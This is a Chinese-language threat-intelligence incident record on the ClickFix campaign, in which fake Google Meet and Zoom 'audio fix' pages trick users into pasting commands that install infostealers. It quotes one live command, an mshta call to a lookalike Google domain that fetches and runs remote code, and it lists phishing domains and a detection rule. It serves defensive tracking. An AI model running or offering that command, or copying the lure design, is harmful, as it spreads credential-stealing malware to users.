---
title: "[事件] ClickFix 假Google Meet与Zoom麦克风音频故障修复命令窃密"
category: "ClickFix命令诱导"
hop: "Hop 28B"
active_period: "2024–2026"
region: "全球 Web3 / DeFi 与企业 Workspace 用户"
target_os: "Windows / macOS"
schema_version: v2.2
status: verified
sources_count: 2
tags:
  - 事件档案
  - ClickFix命令诱导
  - "Hop 28B"
---

# [事件] ClickFix 假Google Meet与Zoom麦克风音频故障修复命令窃密

> **归属类别**：`[ClickFix命令诱导] ClickFix Inducement` ｜ **活跃周期**：2024–2026 ｜ **主要波及地区**：全球 Web3 / DeFi 与企业 Workspace 用户 ｜ **目标端侧**：Windows / macOS ｜ **关联组织/家族**：Slavic Nation Empire / Scamquerteo

## 一、事件核心摘要

Sekoia（Phantom Meet）与 Malwarebytes（2026-07）持续追踪仿冒 Google Meet（如 `meet.google.com-join.us`）与 Zoom（`us18web-zoom.us`）页面的 ClickFix 攻击：页面伪报麦克风/耳机驱动异常并展示 `Try Fix` 按钮，诱骗运行 `mshta` 或 PowerShell/zsh 投递 StealC、Rhadamanthys 与 AMOS。

## 二、4 阶段端侧诱骗与交互行为链

- 1. 仿冒会议链接精准引流：向 Web3/企业用户投递高仿 Google Meet/Zoom 会议邀请链接。
- 2. 弹窗伪报麦克风/耳机故障：进入假会议页立即弹出硬件权限或音频驱动异常警告。
- 3. 点击 `Try Fix` 劫持剪贴板：写入 `mshta https://googIedrivers.com/fix-error` 或 PowerShell/Base64 zsh 命令。
- 4. 跨平台落地窃密木马：受害者按提示粘贴执行后感染 StealC/Rhadamanthys（Windows）或 AMOS（macOS）。

## 三、关键指标、损失数据与伪装特征（IoCs / Markers）

- 仿冒域：`meet.google.com-join.us`、`us18web-zoom.us`、`googIedrivers.com/fix-error`。

## 四、一手权威报告逐字原话

> For Windows users, clicking on the “Try Fix” button results in copying the following command into the clipboard: mshta hxxps://googIedrivers[.]com/fix-error

## 五、端侧安全检测智能体防御锚点（SG / HSDR / page-tagger / 3B Agent）

- page-tagger: 拦截非官方会议域名弹出“麦克风异常+按 Win+R 粘贴修复”界面。

## 六、一手权威信源

- [ClickFix tactic: The Phantom Meet Infostealer Campaign - Sekoia](https://www.sekoia.com/blog/clickfix-tactic-the-phantom-meet)
- [Fake Google and Cloudflare verification pages spread multiple malware families - Malwarebytes (2026)](https://www.malwarebytes.com/blog/threat-intel/2026/07/fake-google-and-cloudflare-verification-pages-spread-multiple-malware-families)

### 实测在野样本逆向剖析（直接挂载）
- [[[sample] ClickFix_GoogleMeetWebRTC_293addd9]] — 2026-07-08 捕获的 111.5 KB 顶级拟真 ClickFix 实样 `call.html`：完整复刻包含 WebSocket `/signal` 信令、Google STUN 服务器、参会人搜索与聊天框的 **Google Meet 会议室**，再弹出音视频驱动故障诱导 `Win + R` + `Ctrl + V`，甚至在合法 `sites[.]google[.]com/view/audio-driver-fix` 搭建配套排障页增强可信度。
